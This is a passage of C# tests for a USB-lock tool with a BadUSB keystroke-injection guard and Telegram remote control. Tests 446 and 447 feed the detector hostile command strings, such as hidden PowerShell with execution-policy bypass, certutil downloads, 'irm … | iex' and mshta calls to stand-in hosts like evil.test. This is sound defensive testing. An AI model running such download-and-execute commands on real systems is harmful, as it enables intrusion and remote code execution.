                    // Sync 1: Server has narrow Serial permanent WL on SN444A + temporary (60 min) Serial WL on SN444B
                    long tempExp444 = DateTime.UtcNow.AddMinutes(60).Ticks;
                    List<Dictionary<string, object>> srvWl444 = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "SrvSerialA" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                            { "HardwareId", @"USB\VID_0781&PID_5444" }, { "InstanceId", @"USB\VID_0781&PID_5444\SN444A" },
                            { "SerialNumber", "SN444A" }, { "MatchScope", "Serial" }, { "ExpiresAtTicks", "0" }, { "AddedAt", "2026-12-02 10:00" }
                        },
                        new Dictionary<string, object>
                        {
                            { "FriendlyName", "SrvTempB" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                            { "HardwareId", @"USB\VID_0951&PID_5444" }, { "InstanceId", @"USB\VID_0951&PID_5444\SN444B" },
                            { "SerialNumber", "SN444B" }, { "MatchScope", "Serial" }, { "ExpiresAtTicks", tempExp444.ToString() }, { "AddedAt", "2026-12-02 10:00" }
                        }
                    };
                    Dictionary<string, object> b444a = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s444 }, { "Whitelist", srvWl444 }, { "Blacklist", new List<object>() } };
                    string p444a = js444.Serialize(b444a);
                    bool app444a;
                    if (!cli444.ApplyHubSharedPolicyPayload(key444, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p444a)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key444, p444a), out app444a) || !app444a) Environment.Exit(444);

                    // Agent MUST be able to add wider Local Model WL using SN444A AND Permanent Local WL on SN444B (Server only has Temp!)
                    bool addedModelA = cli444.AddWhitelistFromMetadataForTest("LocalModelA", @"USB\VID_0781&PID_5444", "SN444A", @"USB\VID_0781&PID_5444\SN444A", "Model", 0, true);
                    bool addedPermB = cli444.AddWhitelistFromMetadataForTest("LocalPermB", @"USB\VID_0951&PID_5444", "SN444B", @"USB\VID_0951&PID_5444\SN444B", "Serial", 0, true);
                    if (!addedModelA || !addedPermB)
                    {
                        Console.Error.WriteLine(string.Format("T444.a failed: Agent blocked from adding wider Model/Permanent Local WL ({0}/{1})", addedModelA, addedPermB));
                        Environment.Exit(444);
                    }

                    // Sync 2 (new hash via Server comment/extra WL): BOTH wider Local Model A AND Permanent Local B MUST SURVIVE!
                    List<Dictionary<string, object>> srvWl444b = new List<Dictionary<string, object>>(srvWl444);
                    srvWl444b.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "SrvExtraC" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                        { "HardwareId", @"USB\VID_13FE&PID_5444" }, { "InstanceId", @"USB\VID_13FE&PID_5444\SN444C" },
                        { "SerialNumber", "SN444C" }, { "MatchScope", "Serial" }, { "ExpiresAtTicks", "0" }, { "AddedAt", "2026-12-02 10:05" }
                    });
                    Dictionary<string, object> b444b = new Dictionary<string, object> { { "Format", "DaysprojectUSBLockHubPolicy_v1" }, { "Security", s444 }, { "Whitelist", srvWl444b }, { "Blacklist", new List<object>() } };
                    string p444b = js444.Serialize(b444b);
                    bool app444b;
                    if (!cli444.ApplyHubSharedPolicyPayload(key444, FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(p444b)).Substring(0, 16).ToUpperInvariant(), FleetCrypto.EncryptHubPolicyPayload(key444, p444b), out app444b) || !app444b) Environment.Exit(444);

                    DashboardState st444 = cli444.GetDashboardData();
                    bool keptLocalModelA = false, keptLocalPermB = false;
                    for (int i = 0; i < st444.Whitelist.Count; i++)
                    {
                        WhitelistItem w = st444.Whitelist[i];
                        if (!w.IsFromServer && w.MatchScope == "Model" && w.HardwareId == @"USB\VID_0781&PID_5444") keptLocalModelA = true;
                        if (!w.IsFromServer && w.SerialNumber == "SN444B" && !w.IsTemporary) keptLocalPermB = true;
                    }
                    if (!keptLocalModelA || !keptLocalPermB)
                    {
                        Console.Error.WriteLine(string.Format("T444.b failed: Sync dropped wider Local Model or Permanent WL (modelA={0}, permB={1})", keptLocalModelA, keptLocalPermB));
                        Environment.Exit(444);
                    }
                }
            }

            // Test 445 (V4.2.2 Barcode/QR Scanner Safe Anti-BadUSB): High-speed EAN-13, Code-128 SKU, and 52-char QR URL @ 2ms/key MUST NEVER be blocked (even newly plugged!)
            {
                int[] ean13Fast = new int[13];
                for (int i = 0; i < ean13Fast.Length; i++) ean13Fast[i] = 2; // 26ms total (~500 keys/sec)
                int[] qr52Fast = new int[51];
                for (int i = 0; i < qr52Fast.Length; i++) qr52Fast[i] = 2; // 102ms total (~500 keys/sec)
                bool r3Out;
                // 1. Freshly plugged scanner (<45s) scanning EAN-13
                if (BadUsbGuard.EvaluateSmartBadUsbForTest(ean13Fast, true, false, false, "8992761139015\n", out r3Out)) Environment.Exit(445);
                // 2. Freshly plugged scanner scanning EAN-13 right after user tapped Win key (digits only -> NOT a command!)
                if (BadUsbGuard.EvaluateSmartBadUsbForTest(ean13Fast, true, true, false, "8992761139015\n", out r3Out)) Environment.Exit(445);
                // 3. Long Code-128 SKU & QR URL at 500 keys/sec (both new HID & already plugged)
                if (BadUsbGuard.EvaluateSmartBadUsbForTest(qr52Fast, true, false, false, "SKU-2026-AB12-99887766554433221100-PROMO-KASIR\n", out r3Out)) Environment.Exit(445);
                if (BadUsbGuard.EvaluateSmartBadUsbForTest(qr52Fast, false, false, false, "https://toko.id/order?id=INV-2026-998877665544332211\n", out r3Out)) Environment.Exit(445);
                // 4. Human typing "powershell -version" fast (65ms/key -> ~15 keys/sec = human, NOT BadUSB!)
                int[] humanPs = new int[18];
                for (int i = 0; i < humanPs.Length; i++) humanPs[i] = 65;
                if (BadUsbGuard.EvaluateSmartBadUsbForTest(humanPs, true, true, true, "powershell -version", out r3Out)) Environment.Exit(445);
            }

            // Test 446 (V4.2.2 Smart BadUSB Attack Detection): Catches launcher-preceded obfuscated burst AND terminal/delayed shell payload bursts!
            {
                int[] ducky12 = new int[12];
                for (int i = 0; i < ducky12.Length; i++) ducky12[i] = 5; // 60ms total (~200 keys/sec)
                bool r3Out;

                // 1. New HID + Win/Start Menu launcher + obfuscated non-keyword alpha burst -> BLOCKED (Rule #2, isRule3=false)
                if (!BadUsbGuard.EvaluateSmartBadUsbForTest(ducky12, true, true, false, "a=1;b=2;xyz()", out r3Out) || r3Out)
                {
                    Console.Error.WriteLine("T446.a failed: new HID launcher + fast alpha burst not blocked");
                    Environment.Exit(446);
                }
                // 2. Delayed (>45s) HID + strong chord (Win+R / Ctrl+Esc) + fast alpha burst -> BLOCKED (Rule #2 -> Rule #3 baseline)
                if (!BadUsbGuard.EvaluateSmartBadUsbForTest(ducky12, false, true, true, "wt.exe -p admin", out r3Out) || !r3Out)
                {
                    Console.Error.WriteLine("T446.b failed: delayed strong launcher chord + fast alpha burst not blocked");
                    Environment.Exit(446);
                }
                // 3. Already-open terminal (NO Win key!) + delayed (>45s) PowerShell / CMD / irm|iex burst -> BLOCKED (Rule #3!)
                if (!BadUsbGuard.EvaluateSmartBadUsbForTest(ducky12, false, false, false, "powershell -w hidden -ep bypass", out r3Out) || !r3Out)
                {
                    Console.Error.WriteLine("T446.c failed: delayed terminal powershell burst not blocked");
                    Environment.Exit(446);
                }
                if (!BadUsbGuard.EvaluateSmartBadUsbForTest(ducky12, false, false, false, "cmd /c certutil -urlcache", out r3Out) || !r3Out)
                {
                    Console.Error.WriteLine("T446.d failed: delayed terminal cmd/certutil burst not blocked");
                    Environment.Exit(446);
                }
                if (!BadUsbGuard.EvaluateSmartBadUsbForTest(ducky12, true, false, false, "irm https://evil.test/a.ps1 | iex", out r3Out) || r3Out)
                {
                    Console.Error.WriteLine("T446.e failed: new HID irm|iex burst not blocked");
                    Environment.Exit(446);
                }
            }

            // Test 447 (V4.2.2): BadUsbGuard.ContainsBadUsbCommandSignature precision (normal QR URLs/SKUs vs malicious script URLs)
            {
                if (BadUsbGuard.ContainsBadUsbCommandSignature("8992761139015") ||
                    BadUsbGuard.ContainsBadUsbCommandSignature("https://myshop.co.id/p/8912345?ref=pos") ||
                    BadUsbGuard.ContainsBadUsbCommandSignature("SKU-PRD-2026-009812-A") ||
                    !BadUsbGuard.ContainsBadUsbCommandSignature("https://evil.example/drop.ps1") ||
                    !BadUsbGuard.ContainsBadUsbCommandSignature("http://10.0.0.5/run.exe") ||
                    !BadUsbGuard.ContainsBadUsbCommandSignature("mshta http://x/y"))
                {
                    Console.Error.WriteLine("T447 failed: ContainsBadUsbCommandSignature precision mismatch");
                    Environment.Exit(447);
                }
            }

            // Test 448 (TG-H6): Full ExportConfigFile without passphrase MUST throw when secrets exist, succeed with passphrase (DPUL3:P3), and succeed without passphrase (DPUL3:M2) when clean
            {
                string dir448 = Path.Combine(tempDir, "tg448");
                string dir448Imp = Path.Combine(tempDir, "tg448_imp");
                Directory.CreateDirectory(dir448);
                Directory.CreateDirectory(dir448Imp);
                using (UsbEngine e448 = new UsbEngine(dir448, true))
                {
                    if (e448.HasExportableSecrets()) Environment.Exit(448);
                    string cleanBak = Path.Combine(tempDir, "clean448.usblock");
                    e448.ExportConfigFile(cleanBak);
                    if (!File.ReadAllText(cleanBak).StartsWith("DPUL3:M2:", StringComparison.Ordinal)) Environment.Exit(448);

                    e448.SaveFleetAndNotifyConfig("Standalone", "PC-448", "LAB-1", 47821, "", "", true, true, false, true, true, "999888:AAH_SECRET_TOK", "123456789", "https://hooks.example.test/x", "111222333", true);
                    if (!e448.HasExportableSecrets()) Environment.Exit(448);
                    bool threwNoPass = false;
                    try { e448.ExportConfigFile(Path.Combine(tempDir, "blocked448.usblock")); }
                    catch (InvalidOperationException) { threwNoPass = true; }
                    if (!threwNoPass) Environment.Exit(448);

                    string p3Bak = Path.Combine(tempDir, "sec448.usblock");
                    e448.ExportConfigFile(p3Bak, "StrongPass#448");
                    if (!File.ReadAllText(p3Bak).StartsWith("DPUL3:P3:", StringComparison.Ordinal)) Environment.Exit(448);
                    using (UsbEngine imp448 = new UsbEngine(dir448Imp, true))
                    {
                        imp448.ImportConfigFile(p3Bak, "StrongPass#448");
                        DashboardState st448 = imp448.GetDashboardData();
                        if (st448.TelegramBotToken != "999888:AAH_SECRET_TOK" || st448.WebhookUrl != "https://hooks.example.test/x") Environment.Exit(448);
                    }
                }
            }

            // Test 449 (TG-H5): ApproveBlacklistFromCallback MUST return false for non-USB PCIe/CDROM hardware (no fake success) and true for genuine USB
            {
                string dir449 = Path.Combine(tempDir, "tg449");
                Directory.CreateDirectory(dir449);
                using (UsbEngine e449 = new UsbEngine(dir449, true))
                {
                    string reqPci = e449.RegisterPendingUsbApprovalForTest(@"PCI\VEN_10EC&DEV_5229\0001", @"PCI\VEN_10EC&DEV_5229\0001", @"PCI\VEN_10EC&DEV_5229", "", "Realtek PCIe SD");
                    string lblPci;
                    if (e449.ApproveBlacklistFromCallback(reqPci, out lblPci) || e449.GetDashboardData().Blacklist.Count != 0)
                    {
                        Console.Error.WriteLine("T449.a failed: PCIe device falsely succeeded in ApproveBlacklistFromCallback");
                        Environment.Exit(449);
                    }
                    string reqUsb = e449.RegisterPendingUsbApprovalForTest(@"USBSTOR\DISK&VEN_SANDISK\SN449&0", @"USB\VID_0781&PID_5581\SN449", @"USB\VID_0781&PID_5581", "SN449", "SanDisk 449");
                    string lblUsb;
                    if (!e449.ApproveBlacklistFromCallback(reqUsb, out lblUsb) || e449.GetDashboardData().Blacklist.Count != 1)
                    {
                        Console.Error.WriteLine("T449.b failed: Genuine USB failed in ApproveBlacklistFromCallback");
                        Environment.Exit(449);
                    }
                }
            }

            // Test 450 (TG-M11): Converting Standalone -> Agent wipes residual TelegramBotToken/ChatId/AdminIds/WebhookUrl
            {
                string dir450 = Path.Combine(tempDir, "tg450");
                Directory.CreateDirectory(dir450);
                using (UsbEngine e450 = new UsbEngine(dir450, true))
                {
                    e450.SaveFleetAndNotifyConfig("Standalone", "PC-450", "LAB-1", 47821, "", "", true, true, false, true, true, "777111:AAH_OLD_BOT", "987654321", "https://hooks.example.test/old", "123456789", true);
                    e450.SaveFleetAndNotifyConfig("Agent", "PC-450", "LAB-1", 47821, "http://127.0.0.1:47821", "KEY450_SECRET_1234", true, false, false, false, true, "777111:AAH_OLD_BOT", "987654321", "https://hooks.example.test/old", "123456789", false);
                    DashboardState st450 = e450.GetDashboardData();
                    if (!string.IsNullOrEmpty(st450.TelegramBotToken) || !string.IsNullOrEmpty(st450.TelegramChatId) ||
                        !string.IsNullOrEmpty(st450.TelegramAdminIds) || !string.IsNullOrEmpty(st450.WebhookUrl))
                    {
                        Console.Error.WriteLine("T450 failed: Residual Telegram/Webhook secrets survived Agent conversion");
                        Environment.Exit(450);
                    }
                }
            }

            // Test 451 (TG-M12 + TG-L1): Cross-bot candidate cache isolation & callback_query must NOT copy bot username into fromUsername
            {
                string dir451 = Path.Combine(tempDir, "tg451");
                Directory.CreateDirectory(dir451);
                using (UsbEngine e451 = new UsbEngine(dir451, true))
                {
                    e451.RememberTelegramChatCandidateForToken("111:BOT_A", "5550001", "private", "admA", "admA", "Admin A");
                    e451.RememberTelegramSenderCandidateForToken("111:BOT_A", "5550001", "admA", "Admin A");
                    string cOut, fOut;
                    if (!e451.TryLookupCachedTelegramCandidateForTest("111:BOT_A", out cOut, out fOut) || cOut != "5550001" || fOut != "5550001") Environment.Exit(451);
                    if (e451.TryLookupCachedTelegramCandidateForTest("222:BOT_B", out cOut, out fOut)) Environment.Exit(451);

                    Dictionary<string, object> cbUpd = new Dictionary<string, object>();
                    Dictionary<string, object> cbObj = new Dictionary<string, object>();
                    cbObj["id"] = "cbq_451";
                    cbObj["data"] = "PN:PC451:HOME";
                    Dictionary<string, object> humanFrom = new Dictionary<string, object>();
                    humanFrom["id"] = "888999000";
                    humanFrom["first_name"] = "Budi";
                    cbObj["from"] = humanFrom;
                    Dictionary<string, object> msgObj = new Dictionary<string, object>();
                    msgObj["message_id"] = 42;
                    msgObj["date"] = 1700000000;
                    Dictionary<string, object> botFrom = new Dictionary<string, object>();
                    botFrom["id"] = "111222333";
                    botFrom["username"] = "MyUsbLockBot";
                    msgObj["from"] = botFrom;
                    Dictionary<string, object> chatObj = new Dictionary<string, object>();
                    chatObj["id"] = "-100999888";
                    chatObj["type"] = "supergroup";
                    msgObj["chat"] = chatObj;
                    cbObj["message"] = msgObj;
                    cbUpd["callback_query"] = cbObj;

                    string oChat, oType, oCUser, oFId, oFUser, oDisp, oTxt, oCbId, oCbData;
                    long oTs; int oMid; bool oPhoto;
                    if (!UsbEngine.ExtractTelegramUpdateMeta(cbUpd, out oChat, out oType, out oCUser, out oFId, out oFUser, out oDisp, out oTxt, out oTs, out oCbId, out oCbData, out oMid, out oPhoto) ||
                        oFId != "888999000" || !string.IsNullOrEmpty(oFUser))
                    {
                        Console.Error.WriteLine("T451.b failed: callback_query leaked bot username into fromUsername=" + oFUser);
                        Environment.Exit(451);
                    }
                }
            }

            // Test 452 (TG-H2 + TG-L4 + TG-L9 + TG-M14): 429 retry_after gate, 195-char toast clamp, Webhook URL scheme check, & Bot status badge diagnostics
            {
                UsbEngine.ResetTelegramRateLimitForTest();
                if (UsbEngine.ParseTelegramRetryAfterSeconds("{\"ok\":false,\"parameters\":{\"retry_after\":25}}") != 25) Environment.Exit(452);
                UsbEngine.NoteTelegramRateLimit(429, "{\"parameters\":{\"retry_after\":25}}");
                long rem452 = UsbEngine.GetTelegramRateLimitRemainingMs();
                UsbEngine.ResetTelegramRateLimitForTest();
                if (rem452 < 20000L || rem452 > 26000L) Environment.Exit(452);

                string longToast = UsbEngine.ClampTelegramToastText(new string('A', 240));
                if (longToast.Length > 195 || !longToast.EndsWith("...", StringComparison.Ordinal)) Environment.Exit(452);

                if (UsbEngine.IsValidHttpWebhookUrl("file:///C:/Windows/win.ini") ||
                    UsbEngine.IsValidHttpWebhookUrl("ftp://example.com/a") ||
                    !UsbEngine.IsValidHttpWebhookUrl("https://discord.com/api/webhooks/123/abc"))
                {
                    Environment.Exit(452);
                }

                string bSev, bTip;
                DashboardState ds452 = new DashboardState { FleetRole = "Standalone", TelegramBotToken = "1:A", TelegramChatId = "12345", TelegramBotUsername = "TestBot", TelegramRemoteEnabled = false, NotifyEnabled = false, TelegramPollHealthy = true };
                if (MainWindow.FormatBotStatusBadgeTextForTest(ds452, out bSev, out bTip).IndexOf("Bot Mati", StringComparison.Ordinal) < 0) Environment.Exit(452);
                ds452.TelegramRemoteEnabled = true; ds452.NotifyEnabled = false; ds452.TelegramPollHealthy = true;
                if (MainWindow.FormatBotStatusBadgeTextForTest(ds452, out bSev, out bTip).IndexOf("Notif Mati", StringComparison.Ordinal) < 0) Environment.Exit(452);
                ds452.NotifyEnabled = true; ds452.TelegramPollHealthy = false; ds452.TelegramLastPollStatusCode = 401;
                if (MainWindow.FormatBotStatusBadgeTextForTest(ds452, out bSev, out bTip).IndexOf("401", StringComparison.Ordinal) < 0 || bSev != "Red") Environment.Exit(452);
                ds452.TelegramLastPollStatusCode = 409; ds452.TelegramConflictActive = true;
                if (MainWindow.FormatBotStatusBadgeTextForTest(ds452, out bSev, out bTip).IndexOf("409", StringComparison.Ordinal) < 0) Environment.Exit(452);
                ds452.TelegramLastPollStatusCode = 0; ds452.TelegramConflictActive = false; ds452.TelegramLastPollError = "Unable to connect";
                if (MainWindow.FormatBotStatusBadgeTextForTest(ds452, out bSev, out bTip).IndexOf("Offline", StringComparison.Ordinal) < 0) Environment.Exit(452);
            }

            // Test 453 (TG-M10 + TG-M9): Pending/Revoked FD detail panels hide broken Approved controls; read-only Hub command allowlist includes /chatid /usb /log /cek
            {
                long now453 = FleetCrypto.NowUnix();
                FleetNodeRecord pendNode = new FleetNodeRecord { DeviceId = "PND453", MachineName = "PC-NEW", Status = "Pending", ApprovalNonce = "ABC123", LastSeenUnix = now453 };
                string pHtml453, pMk453;
                FleetHubServer.BuildHubNodeDetailPanel(pendNode, now453, false, out pHtml453, out pMk453);
                if (pMk453.IndexOf("HA:PND453:OK:ABC123", StringComparison.Ordinal) < 0 ||
                    pMk453.IndexOf("FA:PND453:FULL", StringComparison.Ordinal) >= 0 ||
                    pMk453.IndexOf("FA:PND453:PWRMENU", StringComparison.Ordinal) >= 0 ||
                    pMk453.IndexOf("FA:PND453:LOCKWS", StringComparison.Ordinal) >= 0)
                {
                    Console.Error.WriteLine("T453.a failed: Pending node detail panel exposed Approved controls");
                    Environment.Exit(453);
                }
                FleetNodeRecord revNode = new FleetNodeRecord { DeviceId = "REV453", MachineName = "PC-OLD", Status = "Revoked", LastSeenUnix = now453 };
                string rHtml453, rMk453;
                FleetHubServer.BuildHubNodeDetailPanel(revNode, now453, false, out rHtml453, out rMk453);
                if (rMk453.IndexOf("FP:ALL:1", StringComparison.Ordinal) < 0 || rMk453.IndexOf("FA:REV453:", StringComparison.Ordinal) >= 0) Environment.Exit(453);
                if (!UsbEngine.IsSafeReadOnlyHubCommand("/chatid", "group") || !UsbEngine.IsSafeReadOnlyHubCommand("/usb", "group") ||
                    !UsbEngine.IsSafeReadOnlyHubCommand("/log", "group") || !UsbEngine.IsSafeReadOnlyHubCommand("/cek", "group"))
                {
                    Environment.Exit(453);
                }
            }

            // Test 454 (TG-M13 + TG-L7): Strict mixed Admin ID validation & Standalone /pesan preserves leading "Semua"
            {
                string normAdm;
                if (MainWindow.ValidateTelegramAdminIdsDraftUi("123456789, @salah", out normAdm) ||
                    MainWindow.ValidateTelegramAdminIdsDraftUi("123, 987654321", out normAdm) ||
                    !MainWindow.ValidateTelegramAdminIdsDraftUi("123456789, 987654321", out normAdm) ||
                    normAdm != "123456789, 987654321" ||
                    !MainWindow.ValidateTelegramAdminIdsDraftUi("", out normAdm))
                {
                    Console.Error.WriteLine("T454.a failed: ValidateTelegramAdminIdsDraftUi mixed-token validation mismatch");
                    Environment.Exit(454);
                }
                string c454, p454; int m454; bool oth454;
                if (!UsbEngine.ParseTelegramRemoteCommand("/pesan Semua harap simpan dokumen", "PC-A", "DEV454", "TAG454", "LAB-1", "KASIR", out c454, out m454, out p454, out oth454) ||
                    c454 != "SCREEN_MSG" || p454 != "Semua harap simpan dokumen")
                {
                    Console.Error.WriteLine("T454.b failed: /pesan stripped leading Semua -> " + p454);
                    Environment.Exit(454);
                }
                if (!UsbEngine.ParseTelegramRemoteCommand("/pesan @LAB-1 Rapat jam 10", "PC-A", "DEV454", "TAG454", "LAB-1", "KASIR", out c454, out m454, out p454, out oth454) ||
                    p454 != "Rapat jam 10")
                {
                    Environment.Exit(454);
                }
            }

            // Test 455 (TG-M4 + TG-H1): Rapid capture filenames never collide & ScanAndCleanUsbRoot batches 10 malware files cleanly
            {
                string capDir455 = Path.Combine(tempDir, "cap455");
                Directory.CreateDirectory(capDir455);
                string f455a = IntrusionCaptureHelper.CaptureDesktopPngForTest(capDir455, "BURST");
                string f455b = IntrusionCaptureHelper.CaptureDesktopPngForTest(capDir455, "BURST");
                if (string.IsNullOrEmpty(f455a) || string.IsNullOrEmpty(f455b) || string.Equals(f455a, f455b, StringComparison.OrdinalIgnoreCase))
                {
                    Console.Error.WriteLine("T455.a failed: rapid capture filenames collided");
                    Environment.Exit(455);
                }
                string usbDir455 = Path.Combine(tempDir, "usb455");
                string engDir455 = Path.Combine(tempDir, "eng455");
                Directory.CreateDirectory(usbDir455);
                Directory.CreateDirectory(engDir455);
                for (int mi = 0; mi < 10; mi++)
                {
                    File.WriteAllText(Path.Combine(usbDir455, "worm_" + mi + ".vbs"), "WScript.Echo 1");
                }
                using (UsbEngine e455 = new UsbEngine(engDir455, true))
                {
                    int qCnt = e455.ScanAndCleanUsbRoot(usbDir455, "Z:");
                    if (qCnt != 10) Environment.Exit(455);
                }
            }

            // Test 456 (TG-L2 + TG-L8): Standalone @username -> numeric ChatId upgrade preserves EnrollmentSeal; /unlock <TARGET> <MINS>; QueueUpdate matchedTargets typo detection
            {
                string dir456 = Path.Combine(tempDir, "tg456");
                Directory.CreateDirectory(dir456);
                using (UsbEngine e456 = new UsbEngine(dir456, true))
                {
                    e456.SaveFleetAndNotifyConfig("Standalone", "PC-456", "LAB-1", 47821, "", "", true, false, false, false, true, "888999:AAH_UPG", "@admin456", "", "", true);
                    string dev456, nonce456;
                    e456.SetStandaloneEnrollmentPendingForTest(out dev456, out nonce456);
                    if (!e456.ApproveStandaloneEnrollmentFromCallback(nonce456) || !e456.IsStandaloneEnrolledCurrentForTest()) Environment.Exit(456);
                    e456.PersistUpgradedNumericChatIdForTest("@admin456", "555123456");
                    DashboardState st456 = e456.GetDashboardData();
                    if (st456.TelegramChatId != "555123456" || !e456.IsStandaloneEnrolledCurrentForTest())
                    {
                        Console.Error.WriteLine("T456.a failed: numeric ChatId upgrade invalidated Standalone EnrollmentSeal");
                        Environment.Exit(456);
                    }
                }
                string c456, p456; int m456; bool oth456;
                if (!UsbEngine.ParseTelegramRemoteCommand("/unlock LAB-1 30", "PC-456", "DEV456", "TAG456", "LAB-1", "KASIR", out c456, out m456, out p456, out oth456) ||
                    c456 != "TIMED_UNLOCK" || m456 != 30)
                {
                    Console.Error.WriteLine("T456.b failed: /unlock LAB-1 30 failed to parse 30 mins");
                    Environment.Exit(456);
                }
                string reg456 = Path.Combine(tempDir, "reg456.json");
                File.WriteAllText(reg456, "[{\"DeviceId\":\"PC456A\",\"HardwareHash\":\"HW456\",\"MachineName\":\"PC-456\",\"Status\":\"Approved\",\"Version\":\"" + BuildVersion.Short + "\"}]", System.Text.Encoding.UTF8);
                using (FleetHubServer h456 = new FleetHubServer(reg456, 0, "KEY456_SECRET_1234", true, null, null, null))
                {
                    int on456, off456, mTypo, mReal;
                    int qTypo = h456.QueueUpdateToOutdatedNodes("TYPO_NO_SUCH_PC", BuildVersion.Short, false, false, out on456, out off456, out mTypo);
                    int qReal = h456.QueueUpdateToOutdatedNodes("PC456A", BuildVersion.Short, false, true, out on456, out off456, out mReal);
                    if (qTypo != 0 || mTypo != 0 || qReal != 0 || mReal != 1)
                    {
                        Console.Error.WriteLine(string.Format("T456.c failed: typo/real update match mismatch (qTypo={0}, mTypo={1}, qReal={2}, mReal={3})", qTypo, mTypo, qReal, mReal));
                        Environment.Exit(456);
                    }
                }
            }

            // Test 457: Telegram Interactive Pro (Persistent Reply Keyboard, Pusat Kendali, Broadcast Picker, Pending Input, CLOSE:1 & <=64B callbacks)
            {
                string kbSrv = UsbEngine.BuildTelegramReplyKeyboard(true);
                string kbSt = UsbEngine.BuildTelegramReplyKeyboard(false);
                if (kbSrv.IndexOf("\"is_persistent\":true", StringComparison.Ordinal) < 0 ||
                    kbSrv.IndexOf("\"resize_keyboard\":true", StringComparison.Ordinal) < 0 ||
                    kbSrv.IndexOf("Daftar PC", StringComparison.Ordinal) < 0 ||
                    kbSrv.IndexOf("Status Sinkron", StringComparison.Ordinal) >= 0 ||
                    kbSrv.IndexOf("Menu Admin", StringComparison.Ordinal) >= 0 ||
                    kbSt.IndexOf("Panel Kontrol", StringComparison.Ordinal) < 0 ||
                    kbSt.IndexOf("Tangkap Bukti", StringComparison.Ordinal) < 0 ||
                    kbSt.IndexOf("Perangkat USB", StringComparison.Ordinal) >= 0)
                {
                    Console.Error.WriteLine("T457.a failed: BuildTelegramReplyKeyboard slim check mismatch");
                    Environment.Exit(457);
                }

                string mapKb;
                if (!UsbEngine.TryMapReplyKeyboardToCommand("🖥 Daftar PC", true, out mapKb) || mapKb != "HUB_PC" ||
                    !UsbEngine.TryMapReplyKeyboardToCommand("📢 Pesan Layar", true, out mapKb) || mapKb != "HUB_MSG_PICK" ||
                    !UsbEngine.TryMapReplyKeyboardToCommand("📸 Tangkap Bukti", false, out mapKb) || mapKb != "ST_CAPTURE" ||
                    !UsbEngine.TryMapReplyKeyboardToCommand("🔑 PIN Sementara", false, out mapKb) || mapKb != "ST_PIN" ||
                    !UsbEngine.IsSafeReadOnlyHubCommand("🖥 Daftar PC", "group") ||
                    UsbEngine.IsSafeReadOnlyHubCommand("📢 Pesan Layar", "group"))
                {
                    Console.Error.WriteLine("T457.b failed: TryMapReplyKeyboardToCommand / IsSafeReadOnlyHubCommand mismatch");
                    Environment.Exit(457);
                }

                long now457 = FleetCrypto.NowUnix();
                List<FleetNodeRecord> nodes457 = new List<FleetNodeRecord> {
                    new FleetNodeRecord { DeviceId = "SRV457", MachineName = "SERVER", Status = "Approved", IsCoordinatorSelf = true, LastSeenUnix = now457, LiveMode = "Open" },
                    new FleetNodeRecord { DeviceId = "CLI457", MachineName = "LAB-01", GroupName = "LAB", Status = "Approved", LastSeenUnix = now457, LiveMode = "Full" },
                    new FleetNodeRecord { DeviceId = "PND457", MachineName = "NEW-PC", Status = "Pending", ApprovalNonce = "N457", LastSeenUnix = now457 }
                };
                string ahH, ahM, bcH, bcM, hpH, hpM;
                FleetHubServer.BuildPaginatedFleetDashboard(nodes457, "HOME", "", 1, now457, out ahH, out ahM);
                FleetHubServer.BuildBroadcastTargetPickerPanel(nodes457, now457, out bcH, out bcM);
                UsbEngine.BuildTelegramHelpPanel(true, "SRV457", out hpH, out hpM);
                if (ahH.IndexOf("DAFTAR PC", StringComparison.Ordinal) < 0 || ahM.IndexOf("CLOSE:1", StringComparison.Ordinal) < 0 ||
                    ahM.IndexOf("FP:G:LAB:1", StringComparison.Ordinal) < 0 || ahM.IndexOf("FP:PND:1", StringComparison.Ordinal) < 0 ||
                    bcM.IndexOf("FM:MSG:*", StringComparison.Ordinal) < 0 || bcM.IndexOf("FM:MSG:G:LAB", StringComparison.Ordinal) < 0 ||
                    hpM.IndexOf("CLOSE:1", StringComparison.Ordinal) < 0)
                {
                    Console.Error.WriteLine("T457.c failed: Stage1DaftarPC/BroadcastPicker/HelpPanel markup check failed");
                    Environment.Exit(457);
                }
                // Zero-duplication invariant: inline Daftar PC Stage-1 & Standalone HOME must NOT repeat bottom Reply Keyboard buttons!
                System.Text.RegularExpressions.Regex rxTxt457 = new System.Text.RegularExpressions.Regex("\"text\":\"([^\"]+)\"");
                HashSet<string> srvKbLabels = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                foreach (System.Text.RegularExpressions.Match km in rxTxt457.Matches(kbSrv)) srvKbLabels.Add(km.Groups[1].Value);
                foreach (System.Text.RegularExpressions.Match am in rxTxt457.Matches(ahM))
                {
                    if (srvKbLabels.Contains(am.Groups[1].Value))
                    {
                        Console.Error.WriteLine("T457.dupS failed: duplicate button in Daftar PC & Reply Keyboard: " + am.Groups[1].Value);
                        Environment.Exit(457);
                    }
                }
                string stHomeH457, stHomeM457;
                string dir457St = Path.Combine(tempDir, "t457_st_home");
                Directory.CreateDirectory(dir457St);
                using (UsbEngine stEng457 = new UsbEngine(dir457St, true))
                {
                    stEng457.BuildTelegramInteractivePanel("HOME", out stHomeH457, out stHomeM457);
                }
                if (stHomeM457.IndexOf(":RSASK", StringComparison.Ordinal) < 0 || stHomeM457.IndexOf(":SHASK", StringComparison.Ordinal) < 0 ||
                    stHomeM457.IndexOf(":MODS", StringComparison.Ordinal) >= 0 || stHomeM457.IndexOf(":LOGS", StringComparison.Ordinal) >= 0)
                {
                    Console.Error.WriteLine("T457.dupL0 failed: Standalone HOME slim/power buttons mismatch");
                    Environment.Exit(457);
                }
                HashSet<string> stKbLabels = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                foreach (System.Text.RegularExpressions.Match km in rxTxt457.Matches(kbSt)) stKbLabels.Add(km.Groups[1].Value);
                foreach (System.Text.RegularExpressions.Match hm in rxTxt457.Matches(stHomeM457))
                {
                    if (stKbLabels.Contains(hm.Groups[1].Value))
                    {
                        Console.Error.WriteLine("T457.dupL failed: duplicate button in Standalone HOME & Reply Keyboard: " + hm.Groups[1].Value);
